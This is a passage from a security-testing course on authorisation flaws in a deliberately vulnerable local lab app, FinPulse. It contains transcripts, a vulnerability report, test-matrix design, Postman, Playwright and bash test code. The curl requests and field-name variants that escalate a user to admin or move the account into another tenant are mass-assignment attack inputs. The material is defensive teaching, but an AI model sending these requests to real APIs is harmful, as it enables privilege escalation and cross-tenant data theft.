{"id":1001,"email":"alice@alpha.finpulse.test","displayName":"Alice QA","phone":"+40 700
 000 101","role":"admin","tenantId":"t-alpha","isVerified":true,"creditLimit":999999}
HTTP 200

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3000/api/v1/profile" -H "Authorization: Bearer $ALICE"
{"id":1001,"email":"alice@alpha.finpulse.test","displayName":"Alice QA","phone":"+40 700
 000 101","role":"admin","tenantId":"t-alpha","isVerified":true,"creditLimit":999999}
HTTP 200

qa@finpulse-lab:~$ ALICE2=$(login alice@alpha.finpulse.test 'Alpha#2026'); \
  jwt_part "$ALICE2" 2 | grep -oE '"(tid|role)":"[^"]+"'
"tid":"t-alpha"
"role":"admin"

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X PATCH \
  "http://localhost:3000/api/v1/profile" -H "Authorization: Bearer $ALICE2" -H \
  'Content-Type: application/json' -d '{"tenantId":"t-beta"}'
{"id":1001,"email":"alice@alpha.finpulse.test","displayName":"Alice QA","phone":"+40 700
 000 101","role":"admin","tenantId":"t-beta","isVerified":true,"creditLimit":999999}
HTTP 200

qa@finpulse-lab:~$ ALICE3=$(login alice@alpha.finpulse.test 'Alpha#2026'); curl -s \
  "http://localhost:3000/api/v1/reports" -H "Authorization: Bearer $ALICE3" | grep \
  -oE '"id":[0-9]+,"tenantId":"[a-z-]+"'
"id":1043402,"tenantId":"t-beta"
"id":1043404,"tenantId":"t-beta"
"id":1043406,"tenantId":"t-beta"
```

The same requests against the secure mode:

```console
qa@finpulse-lab:~$ ALICE=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3001/api/v1/profile" -H "Authorization: Bearer $ALICE"
{"id":1001,"email":"alice@alpha.finpulse.test","displayName":"Alice Popescu","phone":"+4
0 700 000 101","role":"analyst","tenantId":"t-alpha","isVerified":true,"creditLimit":500
0}
HTTP 200

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X PATCH \
  "http://localhost:3001/api/v1/profile" -H "Authorization: Bearer $ALICE" -H \
  'Content-Type: application/json' -d \
  '{"displayName":"Alice QA","role":"admin","creditLimit":999999}'
{"error":"bad_request","message":"Field not allowed: role"}
HTTP 400

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3001/api/v1/profile" -H "Authorization: Bearer $ALICE"
{"id":1001,"email":"alice@alpha.finpulse.test","displayName":"Alice Popescu","phone":"+4
0 700 000 101","role":"analyst","tenantId":"t-alpha","isVerified":true,"creditLimit":500
0}
HTTP 200

qa@finpulse-lab:~$ ALICE2=$(login alice@alpha.finpulse.test 'Alpha#2026'); \
  jwt_part "$ALICE2" 2 | grep -oE '"(tid|role)":"[^"]+"'
"tid":"t-alpha"
"role":"analyst"

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X PATCH \
  "http://localhost:3001/api/v1/profile" -H "Authorization: Bearer $ALICE2" -H \
  'Content-Type: application/json' -d '{"tenantId":"t-beta"}'
{"error":"bad_request","message":"Field not allowed: tenantId"}
HTTP 400

qa@finpulse-lab:~$ ALICE3=$(login alice@alpha.finpulse.test 'Alpha#2026'); curl -s \
  "http://localhost:3001/api/v1/reports" -H "Authorization: Bearer $ALICE3" | grep \
  -oE '"id":[0-9]+,"tenantId":"[a-z-]+"'
"id":1043401,"tenantId":"t-alpha"
"id":1043403,"tenantId":"t-alpha"
"id":1043405,"tenantId":"t-alpha"
```

- **The baseline:** `role: analyst`, `tenantId: t-alpha`, `isVerified: true`, `creditLimit: 5000`.
- **Vertical escalation:** in vulnerable mode, `PATCH` answers `200` with `"role":"admin"` and `"creditLimit":999999`, and the re-read confirms the change was saved. The token obtained at the next login contains `"role":"admin"`. Alice is now an administrator, and her credit limit has grown 200-fold.
- **"Sideways" escalation:** the second `PATCH`, with `{"tenantId":"t-beta"}`, moves Alice's account into Org Beta. After a new login, her report list contains `1043402`, `1043404`, `1043406`: the "correct" list, filtered by tenant, becomes the exfiltration channel itself, because the tenant was changed at the source. It is the most elegant proof that a correct access control (the list) is worth nothing if the identity it relies on can be modified by the user.
- **Secure:** both requests return `400` (`Field not allowed: role`, `Field not allowed: tenantId`), the profile stays unchanged (including `displayName`, because the request was rejected as a whole), the new token has `"role":"analyst"`, and the list stays Org Alpha.
:::

::: warning 🕵️ Tester's Eye: Where you find the names of the forbidden fields
Don't guess at random: the names of the sensitive fields almost always appear somewhere in the responses. Read the response of `GET /api/v1/profile` (FinPulse returns `role`, `tenantId`, `isVerified`, `creditLimit`, i.e. exactly the list to try), the responses from `/admin/users`, the OpenAPI schema, the GraphQL introspection and the models in the JavaScript bundle. Then try the variants: another name (`isAdmin`, `is_admin`, `admin`, `roles: ["admin"]`), nested objects (`{"profile":{"role":"admin"}}`, `{"user":{"tenantId":"t-beta"}}`), another body format (`application/x-www-form-urlencoded` with `role=admin`, which many servers parse the same way) and other methods (`PUT /profile`, `POST /users` at creation, `PATCH /admin/users/:id`). Check the effect by **re-reading the state and after re-login**: some APIs answer `200` and ignore the field, others save it without returning it.
:::

::: warning 🐞 QualiAdept Vulnerability Report
**FP-SEC-403 – Mass assignment on `PATCH /api/v1/profile`: the user sets their own `admin` role, tenant, credit limit and verification flag**

| Field | Value |
|---|---|
| Classification | OWASP A01:2021 / A01:2025 Broken Access Control · API3:2023 Broken Object Property Level Authorization · CWE-915 Improperly Controlled Modification of Dynamically-Determined Object Attributes · CWE-269 Improper Privilege Management · WSTG-ATHZ-03 · ASVS 5.0 V8 (8.2.3), V2 (input validation) |
| Severity | **8.6 High** · `CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:H/VI:H/VA:N/SC:N/SI:N/SA:N` |
| Proposed priority | P0 – escalation to administrator and moving into another tenant with a single request, with any account |
| Environment | FinPulse 1.0.0 local, `FINPULSE_MODE=vulnerable`, `http://localhost:3000` |
| Accounts used | `tenantA_user` (alice@alpha.finpulse.test, Org Alpha, analyst) |

**Steps to reproduce:**

1. `GET /api/v1/profile` with Alice's token → `role: analyst`, `tenantId: t-alpha`, `creditLimit: 5000` (baseline).
2. `PATCH /api/v1/profile` with `{"displayName":"Alice QA","role":"admin","creditLimit":999999}` → `200`, the response contains `"role":"admin"`, `"creditLimit":999999`.
3. `GET /api/v1/profile` → the new values are saved.
4. New login as Alice → the JWT payload contains `"role":"admin"`.
5. `PATCH /api/v1/profile` with `{"tenantId":"t-beta"}` → `200`; after a new login, `GET /api/v1/reports` returns Org Beta's reports `1043402`, `1043404`, `1043406`.

**Expected result:** `400 {"error":"bad_request","message":"Field not allowed: role"}` (respectively `tenantId`) and no change saved; only `displayName` and `phone` can be modified, with validation.

**Actual result:** any field in the body is copied into the user record (evidence: the transcript `s4_07_mass_assignment`, the test `mass assignment: role cannot be changed via PATCH /profile` and the three generated tests for `tenantId`, `isVerified`, `creditLimit` in `access-control.spec.ts`, failed in the `vulnerable` project).

**Impact:** full vertical escalation (any user becomes admin), moving into another tenant with access to all its data, manipulating the credit limit (direct financial impact, linked to the business logic of Session 7) and bypassing account verification (`isVerified`).

**Remediation recommendation:** an explicit DTO / allowlist on every write route (a `zod` schema with `.strict()` or the framework's equivalent: `strong_parameters` in Rails, dedicated DTOs in Spring with unknown properties rejected, `extra='forbid'` in Pydantic), rejection of unknown fields with `400`, privileged fields modifiable only through separate administration routes, role-protected and logged.

**Retest:** in `FINPULSE_MODE=secure`, steps 2 and 5 return `400` with the field named in the message, and the profile and token stay `analyst` / `t-alpha` → **fixed (verified)**.
:::

> 💡 Did you know? Mass assignment is a special case of a broader problem that OWASP API Security 2023 merged under the name **BOPLA** (*Broken Object Property Level Authorization*): the same category (API3) covers both **writing** forbidden fields (mass assignment) and **reading** extra fields (*excessive data exposure*, for example `passwordHash` or the national id number in the `GET /users/:id` response, which you test in Session 7). In the 2019 edition, the two were separate (API6 and API3).

### 5.3 Computed fields and "which fields we read back"

Mass assignment has a mirror image: the fields the server **returns** but the user should not see. FinPulse's `PATCH /profile` response returns `creditLimit` and `isVerified`, which are business information decided by an administrator; they are not secrets, but they tell the attacker exactly what to try. The QA rule: for every entity, make two lists, **fields the user may write** (input allowlist) and **fields the user may read** (output allowlist), and test both directions. A new column added to the `users` table (for example `isPartner` or `discountPercent`) must not automatically become either writable or visible.

::: info 🧪 Reflection exercise
A developer proposes to fix FP-SEC-403 with a **denylist**: "we delete the keys `role`, `tenantId`, `isVerified` and `creditLimit` from the body before `Object.assign`". Write three requests that bypass this fix either now or six months from now, after an ordinary change to the model. Which automated test would catch, on every build, a bypass of the "new field added to the model" type? (Hint: the mission in 9.16 and the test `unknown fields are rejected` in the Appendix.)
:::

## Chapter 6: Designing authorisation tests – accounts × objects × methods 🧮

::: info 🧠 Perspective
In the Manual Testing course you learned equivalence classes, boundary values and combinatorial (pairwise) testing on forms and configurations. Authorisation is probably where these techniques pay off the most: the space of combinations grows very fast, and a single forgotten cell (for example "analyst from another tenant on `DELETE`") is exactly where the bug lives. This chapter turns the intuition from chapters 2–5 into a test design you can defend in front of the team and automate.
:::

### 6.1 The three dimensions

![Fig. 10 — The authorisation test space: identities × objects × methods](/images/sessions/security-testing-owasp/sec_s4_en/fig10_test_cube.png)
<span class="image-caption">**Fig. 10** — The authorisation test space: identities × objects × methods:</span>

- **Identities** (5 classes): anonymous, viewer, analyst and admin from tenant A, plus a user from tenant B. Extra roles of a real application (for example `billing`, `support`) are added as further classes.
- **Objects** (5 classes, relative to the identity): own; same tenant, other owner; other tenant; non-existent; malformed (`abc`, `-1`, `0`, a 20-digit number, an invalid UUID). The "other tenant" class is tested with a **real** id from the other tenant, not an invented one, otherwise the test cannot tell BOLA from "non-existent".
- **Methods** (4): `GET`, `POST`, `PATCH`, `DELETE` (plus `PUT`, `HEAD`, `OPTIONS` where they are routed).
- **The takeaway:** 5 × 5 × 4 = 100 combinations **per route**. FinPulse has about 20 routes with an id, so 2,000 cases. Too many for a manual session, few enough for an automated suite, but not because you write them all by hand.

### 6.2 Equivalence classes and the expected result

The basic idea: for a given route, combinations in the same class must have the **same** result. If you have verified that "analyst from tenant B on an Org Alpha report" returns `404`, you don't need all 3 Org Alpha reports × all Org Beta users; you need one representative of the class. The expected result is read from the policy in Fig. 4 and Fig. 7:

| Identity \ Object | own | same tenant, other owner | other tenant | non-existent | malformed |
|---|---|---|---|---|---|
| anonymous | 401 | 401 | 401 | 401 | 401 |
| viewer (A) | 200 / 403* | 403 | 404 | 404 | 400 |
| analyst (A) | 200 | 200 / 403* | 404 | 404 | 400 |
| admin (A) | 200 | 200 | 404 | 404 | 400 |
| analyst (B) | 200 | 200 / 403* | 404 | 404 | 400 |

`*` depends on the resource: `confidential` reports are forbidden for viewers, another owner's orders are forbidden for anyone who is not an admin. A table like this, filled in **per resource**, is exactly the documentation ASVS 5.0 asks for in section 8.1 and, most of the time, it does not exist before the tester arrives. Writing it is already a contribution: the team discovers they had never agreed on what a viewer should see.

### 6.3 Pairwise: all pairs, not all combinations

Pairwise testing starts from the observation that most defects appear at the interaction of **two** parameters, not three. For three dimensions with 5, 5 and 4 values, the minimum number of rows covering **all pairs** is 5 × 5 = 25 (every identity with every object class), and the method is chosen so that every identity and every object class appears with all four methods. A simple construction: method = (identity index + object index) mod 4.

| Identity \ Object | own | same tenant | other tenant | non-existent | malformed |
|---|---|---|---|---|---|
| anonymous | GET | POST | PATCH | DELETE | GET |
| viewer (A) | POST | PATCH | DELETE | GET | POST |
| analyst (A) | PATCH | DELETE | GET | POST | PATCH |
| admin (A) | DELETE | GET | POST | PATCH | DELETE |
| analyst (B) | GET | POST | PATCH | DELETE | GET |

Every row contains all four methods, and so does every column: 25 cases instead of 100 cover all identity–object, identity–method and object–method pairs. Tools such as PICT (Microsoft, open source) or the generators in test libraries build such tables automatically for larger dimensions.

![Fig. 11 — How many tests? Exhaustive vs pairwise vs the "risk must-haves"](/images/sessions/security-testing-owasp/sec_s4_en/fig11_pairwise.png)
<span class="image-caption">**Fig. 11** — How many tests? Exhaustive vs pairwise vs the "risk must-haves":</span>

- **Exhaustive** (100 per route) is feasible only when automated and only on the most critical routes.
- **Pairwise** (25) is the starting point for every new route.
- **Pairwise + risk must-haves** (in the example, 25 + 6 = 31) is what QualiAdept recommends. Pairwise guarantees the pairs, but not the **exact** combination where the bug lives, so some cells are never reduced.
- **The S4 matrix** (10 operations × 5 identities = 50 cells) is the practical, operation-oriented form you automate in Chapter 7.

**Risk must-haves** (never removed by any reduction):

1. every route with an id × a user from **another tenant**, with a real id (BOLA);
2. every `/admin/*` route or privileged function × **viewer** and × **analyst** (BFLA);
3. every write route (`POST`, `PUT`, `PATCH`) × the **forbidden fields** (`role`, `tenantId`, `ownerId`, `isVerified`, `creditLimit`) (mass assignment);
4. **anonymous** on every protected route (`401`);
5. every **sub-resource** (`/comments`, `/attachments`, `/export`) × another tenant;
6. admin × an object from **another tenant** (the admin has the role, not the tenant).

::: tip 💡 QualiAdept Analogy: Testing the keys when a new building is handed over
When the builder hands over a block of 40 flats, the inspection committee does not try every key in every door (1,600 attempts). It tries each key in its own door (it must open), each key in the neighbour's door on the same floor and in the one on the floor above (it must not open), the caretaker's key in the basement door, and **all** keys in the door of the plant room. Pairwise is "the key in the neighbour's door"; the risk must-haves are the plant room.
:::

### 6.4 Postman: the session's authorisation collection

Postman (free plan) is the fastest tool for a first manual pass and for a collection the team can run in CI with **Newman**. The session's collection, `examples/s4/postman/FinPulse_S4_Authorization_EN.postman_collection.json`, has five folders:

| Folder | What it contains | What it checks |
|---|---|---|
| `00 Lab reset` | `POST /__lab/reset`, clears the cached tokens | start from the seed |
| `01 BOLA – objects across tenants` | 7 requests: reports, comments, UUID invoice, order | `404` + body identical to "non-existent" |
| `02 RBAC / BFLA – functions and classification` | 8 requests: anonymous, viewer, analyst, cross-tenant admin | `401`, `403` with a generic body, `404` for another tenant |
| `03 Mass assignment – PATCH /profile` | 4 requests: `role`, `tenantId`, re-read, legitimate PATCH | `400 Field not allowed: …`, profile unchanged |
| `04 Matrix (data-driven)` | a single request `GET {{baseUrl}}{{path}}` | 30 iterations from `authz_matrix.csv` |

(The names above are those of the English copy, `FinPulse_S4_Authorization_EN.postman_collection.json`, in the English source ZIP; the course repository has the Romanian original, `FinPulse_S4_Authorization.postman_collection.json`, with the same requests and tests.) Each request declares its identity (`const actor = 'alice';`) in its pre-request script, which obtains the token once per run and puts it in the `Authorization` header:

```javascript
const actor = 'alice';
// Logs in the identity in 'actor' once per run and caches its token; actor = anon → no Authorization header (expect 401).
const accounts = {
  alice: ['alice@alpha.finpulse.test', 'Alpha#2026'], admin: ['admin@alpha.finpulse.test', 'Admin#2026'],
  vera: ['vera@alpha.finpulse.test', 'Viewer#2026'], bob: ['bob@beta.finpulse.test', 'Beta#2026'] };
const setAuth = (t) => pm.request.headers.upsert({ key: 'Authorization', value: 'Bearer ' + t });
if (actor === 'anon') {
  pm.request.headers.remove('Authorization');
} else if (pm.collectionVariables.get('token_' + actor)) {
  setAuth(pm.collectionVariables.get('token_' + actor));
} else {
  pm.sendRequest({ url: pm.variables.get('baseUrl') + '/api/v1/auth/login', method: 'POST',
    header: { 'Content-Type': 'application/json' },
    body: { mode: 'raw', raw: JSON.stringify({ email: accounts[actor][0], password: accounts[actor][1] }) } },
    (err, res) => { const t = res.json().token; pm.collectionVariables.set('token_' + actor, t); setAuth(t); });
}
```

The tests are written for the **secure** policy, as in Playwright:

```javascript
pm.test('status 404', () => pm.response.to.have.status(404));
pm.test('404 identical to a missing id', () => pm.expect(pm.response.json()).to.eql({ error: 'not_found', message: 'Resource not found' }));
```

Running from the command line (Newman, with Node.js 22):

```bash
# the whole collection against the secure mode (every test must pass)
npx newman run examples/s4/postman/FinPulse_S4_Authorization_EN.postman_collection.json \
  --env-var baseUrl=http://localhost:3001 -r cli,junit --reporter-junit-export results/newman-s4.xml
# the same collection against the vulnerable mode: the failures ARE the findings
npx newman run examples/s4/postman/FinPulse_S4_Authorization_EN.postman_collection.json --env-var baseUrl=http://localhost:3000
# only the data-driven matrix, 30 iterations from the CSV
npx newman run examples/s4/postman/FinPulse_S4_Authorization_EN.postman_collection.json \
  --folder "04 Matrix (data-driven, with authz_matrix.csv)" -d examples/s4/postman/authz_matrix.csv --env-var baseUrl=http://localhost:3001
```

The data file has four columns, one row per cell:

```text
id,actor,path,expected
AZ-01,anon,/api/v1/reports/1043401,401
AZ-01,vera,/api/v1/reports/1043401,200
AZ-01,alice,/api/v1/reports/1043401,200
AZ-01,admin,/api/v1/reports/1043401,200
AZ-01,bob,/api/v1/reports/1043401,404
```

> 💡 Did you know? In Postman, the **collection's** pre-request script runs **before** the request's own, so a variable set in the request (`actor`) is not visible to the collection script. That is why, in the session's collection, every request has its own complete pre-request script. The collection is not a step of the lab's CI pipeline (Playwright and the bash scripts run there); its cells are the same as those verified in CI by `authz_matrix.sh` (run https://github.com/gdatcu/qualiadept-security-testing-owasp/actions/runs/48085329303) and by `authz-matrix.spec.ts` (run https://github.com/gdatcu/qualiadept-security-testing-owasp/actions/runs/48085329083), so the expected result of every request is confirmed by the lab.

::: warning 🕵️ Tester's Eye: Two sessions open side by side
In manual exploration, the most efficient pattern is "two browsers, two tenants": Alice in a normal window, Bob in an Incognito window (or two browser profiles, so the `fp_session` cookies do not mix). You perform an action as Bob, copy the request from DevTools → Network with **Copy as cURL**, replace the `Authorization` header (or the cookie) with Alice's and resend it. "Automatic authorisation" extensions in Burp Suite (for example Autorize, from the BApp Store) and the **Access Control Testing** add-on in OWASP ZAP do the same for every request in a session; first check that the edition and version you use support them. Whatever the tool, the result is confirmed manually: a `200` may be correct (a public resource), and a `403` may hide an effect that has already happened.
:::

## Chapter 7: Automating the matrix – Playwright, bash and the CI gate 🤖

::: info 🧠 Perspective
In the automation courses you built fixtures that log in once and reuse the session. For authorisation, the pattern is inverted: each test needs a **different** identity and, often, a clean database, because `DELETE` and `PATCH` tests change the state. The lab's `security-tests/` suite solves both problems: `lab.as(USERS.alice)` returns an identity's headers, and `lab.reset()` restores the seed before every test.
:::

### 7.1 Hand-written tests: one behaviour, one test

The file `security-tests/tests/s4/access-control.spec.ts` contains one test for each important rule. Two examples, copied exactly from the repository:

```typescript
test('BOLA: alice cannot read an Org Beta report (404)', async ({ lab, request, labMode }) => {
  knownVulnerability(labMode, 'API1 BOLA /reports/:id');
  const r = await request.get(`/api/v1/reports/${IDS.reportBeta}`, { headers: await lab.as(USERS.alice) });
  expect(r.status()).toBe(404);
  expect(await r.json()).toEqual({ error: 'not_found', message: 'Resource not found' });
});
```

```typescript
test('mass assignment: role cannot be changed via PATCH /profile', async ({ lab, request, labMode }) => {
  knownVulnerability(labMode, 'API3 mass assignment');
  const h = await lab.as(USERS.alice);
  const r = await request.patch('/api/v1/profile', { headers: h, data: { displayName: 'Alice P.', role: 'admin' } });
  expect(r.status()).toBe(400);
  expect(await r.json()).toEqual({ error: 'bad_request', message: 'Field not allowed: role' });
  const me = await (await request.get('/api/v1/profile', { headers: h })).json();
  expect(me.role).toBe('analyst');
});
```

- **The assertions always describe the secure behaviour.** In the `secure` project (`http://localhost:3001`), the test must pass.
- **`knownVulnerability(labMode, '…')`** is, in `security-tests/lib/fixtures.ts`, a `test.fail(labMode === 'vulnerable', …)`. In the `vulnerable` project, the test **must** fail; if it passes, Playwright reports it as an error ("expected to fail, but passed"). The HTML report thus becomes an inventory of the findings, and an accidental fix in vulnerable mode (or a test that no longer detects anything) shows up immediately.
- **The second step of the mass-assignment test re-reads the profile.** Without it, the test would check only the status code, and an implementation that answers `400` but still saves the field would pass.

### 7.2 The generated matrix: 10 operations × 5 identities

Hand-written tests cover the rules. The matrix covers the **combinations**: every cell in the table below is a separate test, generated from a single definition.

| ID | Operation | anon | vera (viewer A) | alice (analyst A) | admin (A) | bob (analyst B) |
|---|---|---|---|---|---|---|
| AZ-01 | `GET /reports/1043401` (A, internal) | 401 | 200 | 200 | 200 | 404 |
| AZ-02 | `GET /reports/1043405` (A, confidential) | 401 | 403 | 200 | 200 | 404 |
| AZ-03 | `GET /reports/1043402` (B) | 401 | 404 | 404 | 404 | 200 |
| AZ-04 | `GET /invoices/b7e1d9a4-…` (B) | 401 | 404 | 404 | 404 | 200 |
| AZ-05 | `GET /orders/5001` (A, owner alice) | 401 | 403 | 200 | 200 | 404 |
| AZ-06 | `GET /admin/users` | 401 | 403 | 403 | 200 | 403 |
| AZ-07 | `POST /admin/export` | 401 | 403 | 403 | 200 | 403 |
| AZ-08 | `DELETE /admin/users/1003` (A) | 401 | 403 | 403 | 200 | 403 |
| AZ-09 | `DELETE /admin/users/2001` (B) | 401 | 403 | 403 | 404 | 403 |
| AZ-10 | `PATCH /profile {"role":"admin"}` | 401 | 400 | 400 | 400 | 400 |

Notice cells AZ-06…AZ-09 for Bob: `403`, not `404`. Bob is not trying an object but a **function**, and the administration function is forbidden for his role whatever the tenant. The role check runs before the object lookup, so the response reveals nothing about user `1003` or `2001`.

The file `security-tests/tests/s4/authz-matrix.spec.ts` (excerpt):

```typescript
const MATRIX: Row[] = [
  { id: 'AZ-01', method: 'GET', path: `/api/v1/reports/${IDS.reportAlpha}`, finding: 'FP-SEC-401 BOLA', ...row([401, 200, 200, 200, 404], [401, 200, 200, 200, 200]) },
  { id: 'AZ-06', method: 'GET', path: '/api/v1/admin/users', finding: 'FP-SEC-402 BFLA', ...row([401, 403, 403, 200, 403], [401, 200, 200, 200, 200]) },
  { id: 'AZ-10', method: 'PATCH', path: '/api/v1/profile', data: { role: 'admin' }, finding: 'FP-SEC-403 mass assignment', ...row([401, 400, 400, 400, 400], [401, 200, 200, 200, 200]) },
  // … AZ-02 … AZ-09: the full table is in security-tests/tests/s4/authz-matrix.spec.ts
];

test.describe('S4 · authorization matrix (10 operations × 5 identities)', () => {
  test.beforeEach(async ({ lab }) => lab.reset()); // every cell starts from the seed (DELETE / PATCH cells are destructive)
  for (const r of MATRIX) {
    for (const actor of ACTORS) {
      const want = r.secure[actor];
      test(`${r.id} ${r.method} ${r.path} as ${actor} → ${want}`, async ({ lab, request, labMode }) => {
        if (r.vulnerable[actor] !== want) knownVulnerability(labMode as LabMode, `${r.finding} (${r.id}, ${actor})`);
        const headers = actor === 'anon' ? {} : bearer(await lab.login(ACCOUNT[actor]));
        const res = await request.fetch(r.path, { method: r.method, headers, data: r.data });
        expect(res.status(), `${r.method} ${r.path} as ${actor}`).toBe(want);
        if (want === 404) expect(await res.json()).toEqual({ error: 'not_found', message: 'Resource not found' });
        if (want === 403) expect(await res.json()).toEqual({ error: 'forbidden', message: 'Insufficient permissions' });
      });
    }
  }
});
```

- **Each row has two sets of values:** the secure policy (`secure`) and the known behaviour of the vulnerable mode (`vulnerable`). The test is marked as an expected failure **only** in the cells where the two differ; the others (for example `anon → 401`, `admin → 200` on `/admin/users`) must pass in both projects.
- **`test.beforeEach(… lab.reset())`** makes every cell independent. The lab's Playwright configuration runs with `workers: 1` because the tests share the same instance.
- **The test name contains the cell** (`AZ-08 DELETE /api/v1/admin/users/1003 as vera → 403`), so the JUnit report in CI shows the coordinates of a regression directly.

Running locally, from `security-tests/` (with the lab started in both modes):

```bash
npx playwright test tests/s4 --project=secure       # 50 + 16 + 7 = 73 tests, all green (including the FP-SEC-408 retest)
npx playwright test tests/s4 --project=vulnerable   # the same tests; the buggy cells show up as "expected failures"
npx playwright show-report                           # the HTML report, with the knownVulnerability message on every cell
```

The real result in GitHub Actions: in the `security-gates` run https://github.com/gdatcu/qualiadept-security-testing-owasp/actions/runs/48085329083, all 73 S4 tests pass against SECURE (239/239 for the whole suite); in the `vulnerable-demo` run https://github.com/gdatcu/qualiadept-security-testing-owasp/actions/runs/48085329363, the S4 tests give 48 expected failures (28 in the matrix, 14 in `access-control.spec.ts`, 6 in the mission), 25 pass and no result is unexpected.

### 7.3 The same matrix in bash: a gate without dependencies

Not every pipeline has Node.js and Playwright. The script `examples/s4/tools/authz_matrix.sh` performs the same check with `curl` and bash ≥ 4: it logs in with the four accounts, runs the 10 operations for each identity (with `POST /__lab/reset` before every destructive cell), compares each code with the secure policy and exits with code `1` on any deviation, which stops a CI job. The course repository has the Romanian original; the English source ZIP adds `examples/s4/tools/authz_matrix_en.sh`, the same logic with English labels. The outputs below are the real cells of the CI run https://github.com/gdatcu/qualiadept-security-testing-owasp/actions/runs/48085329303, printed with the English labels of `authz_matrix_en.sh`.

::: info 🧪 FinPulse Lab: the automated matrix, vulnerable vs. secure
```console
qa@finpulse-lab:~$ bash tools/authz_matrix_en.sh; echo "exit code: $?"
FinPulse · authorisation matrix · http://localhost:3000 · mode vulnerable
ID     METHOD  RESOURCE (/api/v1)         anon  vera  alice admin bob
AZ-01  GET     /reports/1043401 (A)       401   200   200   200   200*
AZ-02  GET     /reports/1043405 (A, conf) 401   200*  200   200   200*
AZ-03  GET     /reports/1043402 (B)       401   200*  200*  200*  200
AZ-04  GET     /invoices/b7e1d9a4... (B)  401   200*  200*  200*  200
AZ-05  GET     /orders/5001 (A, alice)    401   200*  200   200   200*
AZ-06  GET     /admin/users               401   200*  200*  200   200*
AZ-07  POST    /admin/export              401   200*  200*  200   200*
AZ-08  DELETE  /admin/users/1003 (A)      401   200*  200*  200   200*
AZ-09  DELETE  /admin/users/2001 (B)      401   200*  200*  200*  200*
AZ-10  PATCH   /profile {"role":"admin"}  401   200*  200*  200*  200*

* = deviation from the secure policy (401 anonymous · 403 role · 404 tenant · 400 field)
deviations: 28 of 50 cells
exit code: 1
```

The same matrix against the secure mode:

```console
qa@finpulse-lab:~$ bash tools/authz_matrix_en.sh; echo "exit code: $?"
FinPulse · authorisation matrix · http://localhost:3001 · mode secure
ID     METHOD  RESOURCE (/api/v1)         anon  vera  alice admin bob
AZ-01  GET     /reports/1043401 (A)       401   200   200   200   404
AZ-02  GET     /reports/1043405 (A, conf) 401   403   200   200   404
AZ-03  GET     /reports/1043402 (B)       401   404   404   404   200
AZ-04  GET     /invoices/b7e1d9a4... (B)  401   404   404   404   200
AZ-05  GET     /orders/5001 (A, alice)    401   403   200   200   404
AZ-06  GET     /admin/users               401   403   403   200   403
AZ-07  POST    /admin/export              401   403   403   200   403
AZ-08  DELETE  /admin/users/1003 (A)      401   403   403   200   403
AZ-09  DELETE  /admin/users/2001 (B)      401   403   403   404   403
AZ-10  PATCH   /profile {"role":"admin"}  401   400   400   400   400

* = deviation from the secure policy (401 anonymous · 403 role · 404 tenant · 400 field)
deviations: 0 of 50 cells
exit code: 0
```

- **Vulnerable:** 28 of 50 cells are marked with `*`, and the script exits with `1`. The rows read like a summary of the session: AZ-01…AZ-05 are BOLA (the `bob` column and the Org Alpha columns on Org Beta's objects), AZ-02 and AZ-05 also contain the role checks (`vera`), AZ-06…AZ-09 are BFLA, AZ-10 is mass assignment.
- **Secure:** 0 deviations, exit code `0`. This is the operational definition of "authorisation fixed" for a release: not "we added checks", but "the full matrix passes".
- **What the matrix does not cover:** FP-SEC-408 (list vs detail) and the variants from 6.3 (form-urlencoded, unknown fields, upper-case UUID). The mission tests in `mission-tenant-hardening.spec.ts` cover them (including the FP-SEC-408 retest, green against SECURE since lab v3).
:::

![Fig. 12 — The matrix run: vulnerable vs secure (10 × 5)](/images/sessions/security-testing-owasp/sec_s4_en/fig12_authz_heatmap.png)
<span class="image-caption">**Fig. 12** — The matrix run: vulnerable vs secure (10 × 5):</span>

- **Red** means a deviation from the secure policy; **green**, compliance. In vulnerable mode, the only almost-green columns are `anon` (authentication works) and `admin`: the admin has access to the administration functions anyway, so BFLA is invisible from their account; their column turns red only on Org Beta's objects (AZ-03, AZ-04, AZ-09) and on mass assignment (AZ-10).
- **The takeaway:** a tester who checks the application only with the admin account finds none of the BFLA bugs. The matrix must always contain the **low** roles.

### 7.4 What you tell developers: where the control lives in code

A good authorisation report does not stop at "the check is missing". It says **where** it should live, so that the fix also covers the routes you have not tested yet.

![Fig. 13 — Where access control lives in code (and what you test for each)](/images/sessions/security-testing-owasp/sec_s4_en/fig13_enforcement_points.png)
<span class="image-caption">**Fig. 13** — Where access control lives in code (and what you test for each):</span>

- **1. Authentication** (`requireAuth`) → the `401` test without a token.
- **2. Function / role** (`requireRole('admin')`, applied to the whole `/admin` prefix) → the `403` tests for viewer and analyst.
- **3. Scoped query** (`WHERE tenantId = ?`, possibly a *repository* that adds the condition automatically, or *Row-Level Security* in PostgreSQL) → the `404` tests for another tenant.
- **4. Object / owner** (`order.userId === user.id || isAdmin`) → the `403` tests for non-owners.
- **5. Input and output fields** (`pick(body, ALLOW)`, dedicated serialisers) → the `400` tests for forbidden fields and the check of the fields in the response.
- **The takeaway:** the most robust design has **a single decision point** (a central policy or an authorisation library), called from every route, including sub-resources, exports, search, GraphQL, jobs and webhooks. When you recommend a fix, recommend the place, not just the line.

::: warning 🕵️ Tester's Eye: Four questions for code review
When you receive the pull request with the fix, look for four things (challenge 9.6, `sec-s4-4`, is exactly this exercise): (1) where does the `tenantId` in the query come from: `req.user` (correct) or `req.params`, `req.query`, `req.body`, a header (wrong)? (2) is the check done **in** the query or **after** the object is loaded (the second variant can produce timing differences)? (3) is there a route that receives the same id and does **not** go through the new function (comments, export, history, the old API version)? (4) is there a regression test with two accounts from two tenants for every changed route?
:::

### 7.5 The matrix as a CI quality gate

![Fig. 14 — The authorisation matrix as a CI quality gate](/images/sessions/security-testing-owasp/sec_s4_en/fig14_ci_gate.png)
<span class="image-caption">**Fig. 14** — The authorisation matrix as a CI quality gate:</span>

- **On every pull request,** the lab's `security-gates.yml` workflow starts FinPulse in secure mode and runs the Playwright suite; the bash matrix and the Newman collection can be added as separate steps, with no extra dependencies.
